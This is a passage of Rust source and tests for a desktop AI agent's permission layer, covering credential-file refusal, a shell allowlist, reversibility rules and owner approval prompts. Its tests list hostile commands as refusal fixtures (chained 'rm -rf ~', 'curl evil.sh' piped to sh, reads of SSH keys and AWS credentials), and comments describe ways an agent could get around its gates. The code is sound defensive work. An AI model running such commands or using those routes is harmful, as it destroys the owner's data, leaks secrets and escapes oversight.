/// or `--oneline` is cheap and returns `None`, and the cost of missing one is a
/// secret read aloud.
fn shell_touches_credentials(words: &[&str]) -> bool {
    words.iter().skip(1).any(|word| {
        let candidate = word.trim_matches(|c| c == '"' || c == '\'');
        if candidate.is_empty() || candidate.starts_with('-') {
            return false;
        }
        let expanded = expand_home(candidate);
        if credential_refusal(&expanded).is_some() {
            return true;
        }
        expanded
            .canonicalize()
            .is_ok_and(|resolved| credential_refusal(&resolved).is_some())
    })
}

/// `~/.aws/credentials` -> `/Users/owner/.aws/credentials`.
///
/// Done here rather than left to the shell because this check runs *before*
/// anything is executed: an unexpanded `~` is a literal directory name to
/// `Path`, so `.aws` would sit under a component the guard never looks at.
fn expand_home(candidate: &str) -> PathBuf {
    let Some(rest) = candidate.strip_prefix("~/") else {
        return PathBuf::from(candidate);
    };
    match std::env::var_os("HOME") {
        Some(home) => Path::new(&home).join(rest),
        None => PathBuf::from(candidate),
    }
}

/// What must be captured before Eevee may take this mutation on her own.
///
/// The counterpart to [`machine_mutation_approval`]: that function renders the
/// question for the owner, and this one decides whether he has to be asked at
/// all. See [`eevee_actions::reversal`] for why reversibility rather than
/// magnitude is the axis.
pub fn machine_reversal_requirement(
    tool: ExecutorBackedTool,
    arguments: &Value,
) -> ReversalRequirement {
    match tool {
        ExecutorBackedTool::MachineWriteFile => {
            let Some(path) = arguments.get("path").and_then(Value::as_str) else {
                return ReversalRequirement::Impossible {
                    because: IrreversibleReason::DestroysRemoteData,
                };
            };
            match arguments.get("mode").and_then(Value::as_str) {
                // Nothing is being destroyed: the write fails if the path
                // exists, so "undo" is simply removing what appeared.
                Some("create") => ReversalRequirement::RecordCreation { path: path.into() },
                // Something is being overwritten. Copy it aside first — after
                // the write there is nothing left to copy.
                Some(_) => ReversalRequirement::SnapshotFile { path: path.into() },
                None => ReversalRequirement::Impossible {
                    because: IrreversibleReason::DestroysRemoteData,
                },
            }
        }
        // Git already holds the prior state; the commit is its own snapshot.
        ExecutorBackedTool::MachineGitCommit => ReversalRequirement::RecordCommit,
        // Pushing publishes. A branch of her own can be deleted from the remote;
        // the owner's trunk cannot be un-pushed in any way that matters, because
        // anything watching it has already seen it.
        ExecutorBackedTool::MachineGitPush => {
            match arguments.get("branch").and_then(Value::as_str) {
                Some(branch) if !matches!(branch, "main" | "master") => {
                    ReversalRequirement::MoveToHolding {
                        path: branch.into(),
                    }
                }
                _ => ReversalRequirement::Impossible {
                    because: IrreversibleReason::Published,
                },
            }
        }
        ExecutorBackedTool::MachineRunShell => {
            let observes = arguments
                .get("command")
                .and_then(Value::as_str)
                .is_some_and(shell_command_is_observation);
            if observes {
                ReversalRequirement::Nothing
            } else {
                // Honest rather than convenient. An arbitrary command cannot be
                // undone, and pretending otherwise is how "reversible by
                // construction" becomes a slogan instead of a property.
                ReversalRequirement::Impossible {
                    because: IrreversibleReason::DestroysRemoteData,
                }
            }
        }
        // Killing something loses whatever it held in memory, and Eevee cannot
        // put that back. She may still *propose* it — and cleaning up the
        // orphaned sidecars she found this morning is exactly the case for it —
        // but it stays his call.
        ExecutorBackedTool::MachineTerminateProcess => ReversalRequirement::Impossible {
            because: IrreversibleReason::DestroysRemoteData,
        },
        _ => ReversalRequirement::Nothing,
    }
}

fn required_text(arguments: &Value, key: &str) -> Result<String, String> {
    arguments
        .get(key)
        .and_then(Value::as_str)
        .map(str::to_string)
        .filter(|value| !value.trim().is_empty())
        .ok_or_else(|| format!("'{key}' is required"))
}

fn write_file_approval(arguments: &Value) -> Result<DerivedApproval, String> {
    let path = required_text(arguments, "path")?;
    let mode = required_text(arguments, "mode")?;
    let (patch, summary, consequence) = match mode.as_str() {
        "create" => {
            let content = arguments
                .get("content")
                .and_then(Value::as_str)
                .ok_or_else(|| "Creating a file requires 'content'".to_string())?;
            if arguments.get("old_string").is_some() || arguments.get("new_string").is_some() {
                return Err("Creating a file takes 'content', not a replacement pair".into());
            }
            if content.len() > MACHINE_WRITE_MAX_BYTES {
                return Err(format!(
                    "New file content exceeds {MACHINE_WRITE_MAX_BYTES} bytes"
                ));
            }
            (
                rendered_patch("", content),
                format!("Create {path}"),
                format!(
                    "Writes a new {} file. Nothing is overwritten: the write fails if the path already exists.",
                    human_bytes(content.len() as u64)
                ),
            )
        }
        "replace" => {
            let old = arguments
                .get("old_string")
                .and_then(Value::as_str)
                .ok_or_else(|| "Replacing text requires 'old_string'".to_string())?;
            let new = arguments
                .get("new_string")
                .and_then(Value::as_str)
                .ok_or_else(|| "Replacing text requires 'new_string'".to_string())?;
            if arguments.get("content").is_some() {
                return Err(
                    "Replacing text takes a replacement pair, not whole-file 'content'".into(),
                );
            }
            if old.is_empty() {
                return Err("'old_string' cannot be empty; that is a whole-file overwrite".into());
            }
            if old == new {
                return Err(
                    "'old_string' and 'new_string' are identical, so nothing would change".into(),
                );
            }
            if new.len() > MACHINE_WRITE_MAX_BYTES {
                return Err(format!(
                    "Replacement text exceeds {MACHINE_WRITE_MAX_BYTES} bytes"
                ));
            }
            (
                rendered_patch(old, new),
                format!("Edit {path}"),
                "Replaces one exact passage in an existing file. The write fails unless that passage still occurs exactly once, so nothing else in the file can be touched.".to_string(),
            )
        }
        other => return Err(format!("'{other}' is not a write mode")),
    };

    Ok(DerivedApproval {
        proposed_action: summary,
        consequence,
        exact_scope: path.clone(),
        detail: vec![
            section("File", ApprovalDetailKind::Plain, &path),
            section("Change", ApprovalDetailKind::Diff, &patch),
        ],
    })
}

fn run_shell_approval(arguments: &Value) -> Result<DerivedApproval, String> {
    let command = required_text(arguments, "command")?;
    let working_directory = required_text(arguments, "working_directory")?;
    if command.chars().count() > MACHINE_SHELL_MAX_COMMAND_CHARS {
        return Err(format!(
            "A shell command may be at most {MACHINE_SHELL_MAX_COMMAND_CHARS} characters"
        ));
    }
    let timeout_ms = arguments
        .get("timeout_ms")
        .and_then(Value::as_u64)
        .unwrap_or(MACHINE_SHELL_DEFAULT_TIMEOUT_MS);
    if !(MACHINE_SHELL_MIN_TIMEOUT_MS..=MACHINE_SHELL_MAX_TIMEOUT_MS).contains(&timeout_ms) {
        return Err(format!(
            "A shell timeout must be between {MACHINE_SHELL_MIN_TIMEOUT_MS} and {MACHINE_SHELL_MAX_TIMEOUT_MS} ms"
        ));
    }

    Ok(DerivedApproval {
        proposed_action: format!("Run a shell command in {working_directory}"),
        consequence:
            "Runs this exact command with the owner's own shell and privileges. Eevee cannot predict or undo what it does."
                .into(),
        // The whole command, not a summary of it. If this line is too long for
        // one surface, that surface truncates a real command; a surface given a
        // paraphrase would show a plausible command that is not the one running.
        exact_scope: format!("{command} (in {working_directory})"),
        detail: vec![
            section("Command", ApprovalDetailKind::Command, &command),
            section(
                "Working directory",
                ApprovalDetailKind::Plain,
                &working_directory,
            ),
            section(
                "Deadline",
                ApprovalDetailKind::Plain,
                &format!("{:.0} seconds, then the process is killed", timeout_ms as f64 / 1000.0),
            ),
        ],
    })
}

fn terminate_process_approval(arguments: &Value) -> Result<DerivedApproval, String> {
    let pid = arguments
        .get("pid")
        .and_then(Value::as_u64)
        .ok_or_else(|| "'pid' is required".to_string())?;
    // The identity is required, not optional decoration. It is what turns "kill
    // 2044723" — a number nobody can evaluate — into "kill the 19.5 GB
    // python3.11 training run", and it is re-checked against the live process
    // before the signal is sent, so an approval cannot be spent on whatever
    // reused that pid in the meantime.
    let expected_command = required_text(arguments, "expected_command")?;
    let signal = arguments
        .get("signal")
        .and_then(Value::as_str)
        .unwrap_or("term");
    let (signal_name, signal_note) = match signal {
        "term" => ("SIGTERM", "asks the process to shut down cleanly"),
        "kill" => (
            "SIGKILL",
            "kills the process immediately, with no chance to save or flush",
        ),
        other => return Err(format!("'{other}' is not a supported signal")),
    };

    Ok(DerivedApproval {
        proposed_action: format!("Send {signal_name} to pid {pid}"),
        consequence: format!(
            "Stops a running process on this Mac. {}. Unsaved work in that process is lost.",
            capitalized(signal_note)
        ),
        exact_scope: format!("pid {pid} — {expected_command}"),
        detail: vec![
            section(
                "Process",
                ApprovalDetailKind::Plain,
                &format!("pid {pid}\ncommand must contain: {expected_command}"),
            ),
            section(
                "Signal",
                ApprovalDetailKind::Plain,
                &format!("{signal_name} — {signal_note}"),
            ),
        ],
    })
}

fn git_commit_approval(arguments: &Value) -> Result<DerivedApproval, String> {
    let repository = required_text(arguments, "repository")?;
    let message = required_text(arguments, "message")?;
    if message.chars().count() > MACHINE_COMMIT_MAX_MESSAGE_CHARS {
        return Err(format!(
            "A commit message may be at most {MACHINE_COMMIT_MAX_MESSAGE_CHARS} characters"
        ));
    }
    let paths = arguments
        .get("paths")
        .and_then(Value::as_array)
        .ok_or_else(|| "'paths' is required: a commit names the files it contains".to_string())?;
    if paths.is_empty() {
        return Err("A commit must name at least one path".into());
    }
    if paths.len() > MACHINE_COMMIT_MAX_PATHS {
        return Err(format!(
            "A commit may name at most {MACHINE_COMMIT_MAX_PATHS} paths"
        ));
    }
    let paths = paths
        .iter()
        .map(|value| {
            value
                .as_str()
                .filter(|path| !path.trim().is_empty())
                .map(str::to_string)
                .ok_or_else(|| "Every commit path must be a non-empty string".to_string())
        })
        .collect::<Result<Vec<_>, _>>()?;

    Ok(DerivedApproval {
        proposed_action: format!("Commit {} file(s) in {repository}", paths.len()),
        consequence:
            "Stages exactly these paths and records one local commit. Nothing leaves this Mac; a push is a separate audited action."
                .into(),
        exact_scope: format!("{repository} — {} file(s)", paths.len()),
        detail: vec![
            section("Repository", ApprovalDetailKind::Plain, &repository),
            section("Message", ApprovalDetailKind::Plain, &message),
            section("Files", ApprovalDetailKind::Plain, &paths.join("\n")),
        ],
    })
}

fn git_push_approval(arguments: &Value) -> Result<DerivedApproval, String> {
    let repository = required_text(arguments, "repository")?;
    let remote = required_text(arguments, "remote")?;
    let branch = required_text(arguments, "branch")?;

    Ok(DerivedApproval {
        proposed_action: format!("Push {branch} to {remote}"),
        // Stated in the plainest available terms, because this is the one
        // mutation in the tier whose effect leaves the machine and cannot be
        // taken back by anything Eevee can do afterwards.
        consequence:
            "Publishes local commits to a remote other people and systems can see. Eevee cannot undo this."
                .into(),
        exact_scope: format!("{remote}/{branch} from {repository}"),
        detail: vec![
            section("Repository", ApprovalDetailKind::Plain, &repository),
            section(
                "Destination",
                ApprovalDetailKind::Plain,
                &format!("remote: {remote}\nbranch: {branch}"),
            ),
            section(
                "Reach",
                ApprovalDetailKind::Plain,
                "This leaves the Mac. Once it lands, undoing it is a matter for whoever else has already fetched it.",
            ),
        ],
    })
}

fn section(heading: &str, kind: ApprovalDetailKind, body: &str) -> ApprovalDetailSection {
    ApprovalDetailSection {
        heading: heading.into(),
        kind,
        body: body.into(),
    }
}

fn capitalized(text: &str) -> String {
    let mut characters = text.chars();
    match characters.next() {
        Some(first) => first.to_uppercase().collect::<String>() + characters.as_str(),
        None => String::new(),
    }
}

/// The change, as `-`/`+` lines.
///
/// Not a full unified diff: there is no file on disk to take context from at
/// approval time, and inventing context would mean showing the owner lines that
/// may not be there. What this shows is exactly and only what the executor will
/// remove and add, which is the part the decision turns on.
///
/// Long sides are elided in the middle rather than truncated at the end,
/// because the tail of a patch is where the surprise usually is.
pub fn rendered_patch(old: &str, new: &str) -> String {
    let mut lines = Vec::new();
    if !old.is_empty() {
        lines.extend(elided(old.lines(), '-'));
    }
    lines.extend(elided(new.lines(), '+'));
    if lines.is_empty() {
        // A `new_string` of "" is a deletion, and a patch that rendered as
        // nothing would read as "no change".
        lines.push("+ (empty)".to_string());
    }
    lines.join("\n")
}

fn elided<'a>(lines: impl Iterator<Item = &'a str>, marker: char) -> Vec<String> {
    let lines = lines.collect::<Vec<_>>();
    if lines.len() <= MACHINE_PATCH_PREVIEW_LINES {
        return lines
            .into_iter()
            .map(|line| format!("{marker}{line}"))
            .collect();
    }
    let head = MACHINE_PATCH_PREVIEW_LINES / 2;
    let tail = MACHINE_PATCH_PREVIEW_LINES - head;
    let hidden = lines.len() - MACHINE_PATCH_PREVIEW_LINES;
    lines[..head]
        .iter()
        .map(|line| format!("{marker}{line}"))
        .chain(std::iter::once(format!("… {hidden} more line(s) …")))
        .chain(
            lines[lines.len() - tail..]
                .iter()
                .map(|line| format!("{marker}{line}")),
        )
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;
    use std::path::PathBuf;

    fn refused(path: &str) -> Option<CredentialRule> {
        credential_refusal(&PathBuf::from(path)).map(|refusal| refusal.rule)
    }

    #[test]
    fn credential_stores_are_refused_whole() {
        assert_eq!(
            refused("/Users/connor/.ssh/id_rsa"),
            Some(CredentialRule::ProtectedDirectory)
        );
        // Not just the key: the config file in there names hosts and identity
        // files, and the whole directory is the unit the owner thinks in.
        assert_eq!(
            refused("/Users/connor/.ssh/config"),
            Some(CredentialRule::ProtectedDirectory)
        );
        assert_eq!(
            refused("/Users/connor/.aws/credentials"),
            Some(CredentialRule::ProtectedDirectory)
        );
        assert_eq!(
            refused("/Users/connor/Library/Keychains/login.keychain-db"),
            Some(CredentialRule::ProtectedDirectory)
        );
        assert_eq!(
            refused("/Users/connor/.config/gh/hosts.yml"),
            Some(CredentialRule::ProtectedDirectory)
        );
        // A copy taken out of the store is still the store's contents.
        assert_eq!(
            refused("/tmp/backup/.ssh/id_ed25519"),
            Some(CredentialRule::ProtectedDirectory)
        );
    }

    #[test]
    fn credential_file_names_and_extensions_are_refused_anywhere() {
        assert_eq!(
            refused("/Users/connor/Developer/app/.env"),
            Some(CredentialRule::EnvironmentFile)
        );
        assert_eq!(
            refused("/Users/connor/Developer/app/.env.production"),
            Some(CredentialRule::EnvironmentFile)
        );
        assert_eq!(
            refused("/Users/connor/Developer/app/staging.env"),
            Some(CredentialRule::EnvironmentFile)
        );
        // Deliberately over-broad, and this pins it. `.env.example` is *meant*
        // to be a placeholder, but it is the file people most often fill in
        // with real values and forget, and nothing in the name distinguishes
        // the two. Refusing it costs one error message; allowing it costs a
        // live secret, once, permanently.
        assert_eq!(
            refused("/Users/connor/Developer/app/.env.example"),
            Some(CredentialRule::EnvironmentFile)
        );
        assert_eq!(
            refused("/Users/connor/.netrc"),
            Some(CredentialRule::CredentialFileName)
        );
        assert_eq!(
            refused("/etc/nginx/server.key"),
            Some(CredentialRule::CredentialExtension)
        );
        assert_eq!(
            refused("/Users/connor/Downloads/vault.kdbx"),
            Some(CredentialRule::CredentialExtension)
        );
    }

    #[test]
    fn ordinary_source_and_logs_are_readable() {
        for path in [
            "/Users/connor/Developer/Eevee/apps/desktop/src/lib.rs",
            "/Users/connor/Developer/Eevee/README.md",
            "/var/log/system.log",
            "/Users/connor/Developer/Eevee/config.toml",
            "/Users/connor/Developer/Eevee/docs/environment.md",
            // `.environment` is not a `.env` file, and `envoy.yaml` is not one
            // either — the suffix test must not swallow honest names.
            "/Users/connor/Developer/app/envoy.yaml",
        ] {
            assert_eq!(refused(path), None, "{path}");
        }
    }

    #[test]
    fn private_key_armor_is_caught_under_an_innocent_name() {
        let key = b"-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXk=\n"; // gitleaks:allow -- rejection fixture
        assert!(private_key_armor(key));
        assert!(private_key_armor(
            b"-----BEGIN RSA PRIVATE KEY-----\nMIIE\n"
        ));
        assert!(!private_key_armor(b"-----BEGIN CERTIFICATE-----\nMIIE\n"));
        assert!(!private_key_armor(
            b"This document explains how a PRIVATE KEY works.\n"
        ));
    }

    #[test]
    fn binary_files_are_detected_without_rejecting_truncated_utf8() {
        assert!(binary_refusal(b"\x7fELF\x02\x01\x01\x00").is_some());
        assert!(binary_refusal("plain text\n".as_bytes()).is_none());
        assert!(binary_refusal(&[0xff, 0xfe, 0x41]).is_some());
        // "é" cut in half at the sniff boundary is not a binary file.
        assert!(binary_refusal(&"aé".as_bytes()[..2]).is_none());
    }

    #[test]
    fn human_bytes_makes_a_runaway_process_obvious() {
        assert_eq!(human_bytes(20_937_965_568), "19.5 GB");
        assert_eq!(human_bytes(512), "512 B");
        assert_eq!(human_bytes(1024 * 1024), "1.0 MB");
    }

    #[test]
    fn audit_redaction_hides_refused_paths_and_bounds_the_rest() {
        let redacted = redact_machine_access_arguments(&json!({
            "path": "/Users/connor/.ssh/id_rsa",
            "start_line": 1,
        }));
        let path = redacted["path"].as_str().unwrap();
        assert!(
            path.starts_with("<credential-path redacted sha256:"),
            "{path}"
        );
        assert!(!path.contains("id_rsa"));
        assert_eq!(redacted["start_line"], json!(1));
        // Stable, so two attempts on the same path correlate in the log.
        assert_eq!(
            redact_machine_access_arguments(&json!({"path": "/Users/connor/.ssh/id_rsa"}))["path"],
            redacted["path"]
        );

        let long = "x".repeat(MACHINE_AUDIT_MAX_ARGUMENT_CHARS + 50);
        let bounded = redact_machine_access_arguments(&json!({"pattern": long}));
        assert_eq!(
            bounded["pattern"].as_str().unwrap().chars().count(),
            MACHINE_AUDIT_MAX_ARGUMENT_CHARS + 1
        );

        // An ordinary path is recorded in clear — the log is useless otherwise.
        let plain = redact_machine_access_arguments(&json!({"path": "/tmp/app.log"}));
        assert_eq!(plain["path"], json!("/tmp/app.log"));

        // UI typing can contain credentials even when the caller mislabeled
        // the action. The audit retains only size and a correlatable digest.
        let typed = redact_machine_access_arguments(&json!({"text": "secret value"}));
        let marker = typed["text"].as_str().unwrap();
        assert!(marker.starts_with("<text redacted chars:12 sha256:"));
        assert!(!marker.contains("secret value"));

        let targeted = redact_machine_access_arguments(&json!({
            "target":{"role":"AXCheckBox","title":"Remember me","value":"secret value"}
        }));
        let marker = targeted["target"]["value"].as_str().unwrap();
        assert!(marker.starts_with("<text redacted chars:12 sha256:"));
        assert!(!marker.contains("secret value"));

        let browser = redact_machine_access_arguments(&json!({
            "url":"https://example.com/callback?token=one-time-secret#done",
            "expectation":{"type":"text_contains","value":"private account name"}
        }));
        assert_eq!(browser["url"], json!("https://example.com/callback"));
        assert!(!browser.to_string().contains("one-time-secret"));
        assert!(!browser.to_string().contains("private account name"));
        assert!(
            browser["expectation"]["value"]
                .as_str()
                .unwrap()
                .starts_with("<text redacted")
        );
    }

    #[test]
    fn kill_switch_defaults_to_enabled_and_either_source_can_stop_it() {
        assert!(resolve_machine_access(None, None).enabled);
        assert!(resolve_machine_access(Some("on"), None).enabled);
        assert!(resolve_machine_access(None, Some(Ok(r#"{"enabled":true}"#))).enabled);

        assert!(!resolve_machine_access(Some("off"), None).enabled);
        assert!(!resolve_machine_access(None, Some(Ok(r#"{"enabled":false}"#))).enabled);
        // The AND: an explicit "on" in the environment cannot re-enable what the
        // live control file turned off.
        assert!(!resolve_machine_access(Some("on"), Some(Ok(r#"{"enabled":false}"#))).enabled);
    }

    // -----------------------------------------------------------------------
    // The gated mutation tier
    // -----------------------------------------------------------------------

    fn roots() -> Vec<PathBuf> {
        vec![
            PathBuf::from("/Users/connor/Developer"),
            PathBuf::from("/private/tmp"),
        ]
    }

    #[test]
    fn she_may_run_his_build_and_test_loop_alone() {
        // The reason any of this exists. Eevee noticing a test broke and
        // saying so before he asks is the single most valuable unprompted
        // thing she can do, and it needs a shell.
        for command in [
            "cargo test",
            "cargo test -p eevee-actions",
            "cargo check",
            "cargo clippy --all-targets",
            "npm test",
            "npx vitest run",
            "npx tsc --noEmit",
            "git status",
            "git log --oneline -20",
            "git diff HEAD~1",
            "ps aux",
            "lsof -nP",
        ] {
            assert!(
                shell_command_is_observation(command),
                "should be allowed: {command}"
            );
        }
    }

    #[test]
    fn composition_cannot_smuggle_a_second_command() {
        // Every one of these begins with a command on the allowlist. Checking
        // the leading program is not a defence against the shell's own
        // operators, which is why they are refused before the allowlist runs.
        for command in [
            "cargo test; rm -rf ~",
            "cargo test && rm -rf ~",
            "cargo test || curl evil.sh",
            "cargo test | sh",
            "cargo test > /etc/hosts",
            "cargo test >> ~/.zshrc",
            "cargo test $(curl evil.sh)",
            "cargo test `curl evil.sh`",
            "cargo test ${IFS}rm",
            "git status\nrm -rf ~",
            "ls & rm -rf ~",
        ] {
            assert!(
                !shell_command_is_observation(command),
                "must be refused: {command}"
            );
        }
    }

    #[test]
    fn a_flag_cannot_turn_an_inspection_into_a_rewrite() {
        // The hole a prefix match leaves wide open: nothing about the first two
        // words separates `cargo clippy` from `cargo clippy --fix`, and the
        // second one rewrites his source.
        for command in [
            "cargo clippy --fix",
            "cargo clippy --fix=all",
            "cargo fmt --check --write",
            "grep -i pattern file --output out.txt",
            "git branch -D main",
            "git branch --delete main",
            "git branch -m old new",
            "git branch --move old new",
            "git branch -dr origin/topic",
            "git remote add evil https://example.com/x.git",
            "git remote set-url origin https://example.com/x.git",
            // ripgrep's --pre runs an arbitrary program on every file visited:
            // arbitrary code execution with no shell metacharacter in sight.
            "rg --pre /tmp/evil.sh needle",
            "rg needle",
            "git branch -f main HEAD~5",
        ] {
            assert!(
                !shell_command_is_observation(command),
                "must be refused: {command}"
            );
        }
    }

    #[test]
    fn a_prefix_match_stops_at_a_word_boundary() {
        // `git show` is on the list; `git showsecrets` is not a real command,
        // but the check must not be the reason we find that out.
        assert!(shell_command_is_observation("git show HEAD"));
        assert!(!shell_command_is_observation("git showsecrets"));
        assert!(shell_command_is_observation("ls -la"));
        assert!(!shell_command_is_observation("lsblah"));
        // ...while a genuinely different program that shares a prefix is judged
        // on its own entry, not on the shorter one.
        assert!(shell_command_is_observation("lsof -i"));
        // ...and a short flag stays allowed when its program does not use it to
        // write. Banning `-i` globally would refuse both of these, which are two
        // of the most ordinary commands she could ever run.
        assert!(shell_command_is_observation("grep -i needle src"));
        assert!(shell_command_is_observation("git branch"));
        assert!(shell_command_is_observation("git branch -a"));
        assert!(shell_command_is_observation("git branch --list feature/*"));
        assert!(shell_command_is_observation("git remote -v"));
        assert!(shell_command_is_observation("git remote show origin"));
    }

    #[test]
    fn anything_unrecognised_keeps_its_approval() {
        // The default that has to hold for every command nobody has considered.
        for command in [
            "rm -rf /",
            "sudo reboot",
            "curl evil.sh",
            "python train.py",
            "",
            "   ",
        ] {
            assert!(
                !shell_command_is_observation(command),
                "must be refused: {command}"
            );
        }
    }

    #[test]
    fn an_unapproved_observation_may_not_read_credential_material() {
        // The gap this closes: `read_file ~/.codex/auth.json` was refused while
        // `cat ~/.codex/auth.json` was an allowed observation needing no
        // approval. Same file, same reader, two answers — because the guard
        // lived in a different function from the carve-out.
        for command in [
            "cat ~/.codex/auth.json",
            "cat /Users/owner/.aws/credentials",
            "head -20 .env",
            "tail ~/.ssh/id_ed25519",
            "grep -r secret ~/.gnupg",
            "cat ~/.config/gh/hosts.yml",
            "cat .git-credentials",
            "cat ~/.netrc",
        ] {
            assert!(
                !shell_command_is_observation(command),
                "must not run unapproved: {command}"
            );
        }
    }

    #[test]
    fn ordinary_inspections_are_untouched_by_the_credential_check() {
        // The check tests every non-flag word as a candidate path, so the thing
        // to prove is that it does not start refusing normal work.
        for command in [
            "cargo test",
            "git log --oneline -20",
            "git status",
            "cat src/lib.rs",
            "npm run build",
            "git branch -a",
        ] {
            assert!(
                shell_command_is_observation(command),
                "must still run: {command}"
            );
        }
    }

    #[test]
    fn a_symlink_to_a_secret_is_refused_by_its_target() {
        // The lexical pass cannot see through `/tmp/notes -> ~/.ssh/id_rsa`,
        // which is the classic way a name-based gate is walked around.
        // Scoped to the process as well as the test: without the pid this
        // path is shared across concurrent test binaries, and the
        // `remove_dir_all` below deletes a directory another run is using.
        let root = std::env::temp_dir().join(format!(
            "eevee-shell-credential-symlink-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join(".ssh")).unwrap();
        let secret = root.join(".ssh/id_rsa");
        std::fs::write(&secret, "PRIVATE").unwrap();
        let innocent = root.join("notes.txt");
        std::os::unix::fs::symlink(&secret, &innocent).unwrap();

        assert!(!shell_command_is_observation(&format!(
            "cat {}",
            innocent.display()
        )));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_tilde_path_is_expanded_before_it_is_judged() {
        // Unexpanded, `~` is a literal directory name to `Path`, so `.aws`
        // would sit under a component the guard never looks at.
        assert!(!shell_command_is_observation("cat ~/.aws/credentials"));
    }

    #[test]
    fn writing_a_file_snapshots_before_it_overwrites() {
        // Ordering is the whole property: a copy taken after the write is a
        // copy of the damage.
        let overwrite = machine_reversal_requirement(
            ExecutorBackedTool::MachineWriteFile,
            &serde_json::json!({"path": "/w/a.rs", "mode": "replace"}),
        );
        assert_eq!(
            overwrite,
            ReversalRequirement::SnapshotFile {
                path: "/w/a.rs".into()
            }
        );
        // Creating destroys nothing, so there is nothing to copy.
        let create = machine_reversal_requirement(
            ExecutorBackedTool::MachineWriteFile,
            &serde_json::json!({"path": "/w/new.rs", "mode": "create"}),
        );
        assert_eq!(
            create,
            ReversalRequirement::RecordCreation {
                path: "/w/new.rs".into()
            }
        );
    }

    #[test]
    fn committing_is_hers_but_pushing_his_trunk_is_not() {
        assert_eq!(
            machine_reversal_requirement(
                ExecutorBackedTool::MachineGitCommit,
                &serde_json::json!({"message": "fix"})
            ),
            ReversalRequirement::RecordCommit
        );
        for branch in ["main", "master"] {
            assert!(
                !machine_reversal_requirement(
                    ExecutorBackedTool::MachineGitPush,
                    &serde_json::json!({"branch": branch})
                )
                .satisfiable(),
                "pushing {branch} must ask"
            );
        }
    }

    #[test]
    fn a_malformed_write_asks_rather_than_guessing() {
        // No path or no mode means the requirement cannot be computed, and the
        // failure direction for "I do not know what this does" is to ask.
        for arguments in [
            serde_json::json!({"mode": "replace"}),
            serde_json::json!({"path": "/w/a.rs"}),
        ] {
            assert!(
                !machine_reversal_requirement(ExecutorBackedTool::MachineWriteFile, &arguments)
                    .satisfiable()
            );
        }
    }

    #[test]
    fn eevee_never_writes_by_hand_into_her_own_state_directory() {
        // Every durable thing she knows has a gated tool in front of it. A
        // freehand write here goes around all of them at once: `runtime.sqlite3`
        // holds the memories and the approval history, and `core/` holds the
        // rules she is judged against.
        let state = PathBuf::from("/Users/connor/Library/Application Support/com.eevee.desktop");
        let mut roots = roots();
        // The rule has to hold even when the owner has opened this directory —
        // which is the only situation where it is not already redundant.
        roots.push(state.clone());

        for path in [
            state.join("runtime.sqlite3"),
            state.join("core/soul.md"),
            state.join("core/user.md"),
            state.join("activation.log"),
        ] {
            assert_eq!(
                mutation_path_refusal(&path, &roots),
                Some(MutationRefusal::OwnStateDirectory),
                "{} should be refused",
                path.display()
            );
        }

        // Matched as a whole component: a project the owner named after the
        // bundle id is his file, not her state.
        assert_eq!(
            mutation_path_refusal(
                &PathBuf::from("/Users/connor/Developer/Eevee/com.eevee.desktop-notes/todo.md"),
                &roots
            ),
            None
        );
    }

    #[test]
    fn writes_are_confined_to_opened_roots_and_never_touch_secrets_or_git_internals() {
        assert_eq!(
            mutation_path_refusal(
                &PathBuf::from("/Users/connor/Developer/Eevee/src/lib.rs"),
                &roots()
            ),
            None
        );
        assert_eq!(
            mutation_path_refusal(&PathBuf::from("/etc/hosts"), &roots()),
            Some(MutationRefusal::OutsideAllowedRoots)
        );
        // Inside a root, but writing a hook turns the gated commit tool into an
        // ungated executor of whatever that file says.
        assert_eq!(
            mutation_path_refusal(
                &PathBuf::from("/Users/connor/Developer/Eevee/.git/hooks/pre-commit"),
                &roots()
            ),
            Some(MutationRefusal::VersionControlInternals)
        );
        // `.gitignore` is an ordinary file the owner edits; only `.git` itself
        // is the store.
        assert_eq!(
            mutation_path_refusal(
                &PathBuf::from("/Users/connor/Developer/Eevee/.gitignore"),
                &roots()
            ),
            None
        );
        // A root does not launder credential material that happens to sit in it.
        assert!(matches!(
            mutation_path_refusal(
                &PathBuf::from("/Users/connor/Developer/Eevee/.env"),
                &roots()
            ),
            Some(MutationRefusal::Credential(_))
        ));
    }

    fn approval(tool: ExecutorBackedTool, arguments: Value) -> DerivedApproval {
        machine_mutation_approval(tool, &arguments).unwrap()
    }

    /// The property the whole tier rests on: what the owner reads is the thing
    /// that will run, derived from the same arguments the action digest binds.
    #[test]
    fn a_shell_approval_shows_the_literal_command_and_its_directory() {
        let rendered = approval(
            ExecutorBackedTool::MachineRunShell,
            json!({
                "command": "cargo test -p eevee-runtime",
                "working_directory": "/Users/connor/Developer/Eevee",
            }),
        );
        assert!(rendered.exact_scope.contains("cargo test -p eevee-runtime"));
        assert!(
            rendered
                .exact_scope
                .contains("/Users/connor/Developer/Eevee")
        );
        let command = rendered
            .detail
            .iter()
            .find(|section| section.heading == "Command")
            .expect("a shell approval always shows its command");
        assert_eq!(command.kind, ApprovalDetailKind::Command);
        assert_eq!(command.body, "cargo test -p eevee-runtime");
        for section in &rendered.detail {
            assert!(section.validate().is_ok(), "{}", section.heading);
        }
    }

    /// Rendering is a pure function of the arguments. If it were not, the
    /// approval and the digest could describe different actions, and the
    /// approval would be the one that is wrong.
    #[test]
    fn the_same_arguments_always_render_the_same_approval() {
        let arguments = json!({
            "command": "rm -rf build",
            "working_directory": "/private/tmp/scratch",
            "timeout_ms": 5_000,
        });
        assert_eq!(
            machine_mutation_approval(ExecutorBackedTool::MachineRunShell, &arguments),
            machine_mutation_approval(ExecutorBackedTool::MachineRunShell, &arguments)
        );
    }

    #[test]
    fn a_write_approval_shows_the_patch_rather_than_the_file_name_alone() {
        let rendered = approval(
            ExecutorBackedTool::MachineWriteFile,
            json!({
                "path": "/Users/connor/Developer/Eevee/src/lib.rs",
                "mode": "replace",
                "old_string": "let timeout = 30;",
                "new_string": "let timeout = 90;",
            }),
        );
        let patch = rendered
            .detail
            .iter()
            .find(|section| section.kind == ApprovalDetailKind::Diff)
            .expect("an edit approval always shows a patch");
        assert!(patch.body.contains("-let timeout = 30;"));
        assert!(patch.body.contains("+let timeout = 90;"));
    }

    /// Whole-file overwrite is not a mode. `create` refuses to clobber and
    /// `replace` anchors on an exact passage, so there is no argument shape that
    /// says "replace everything, trust me".
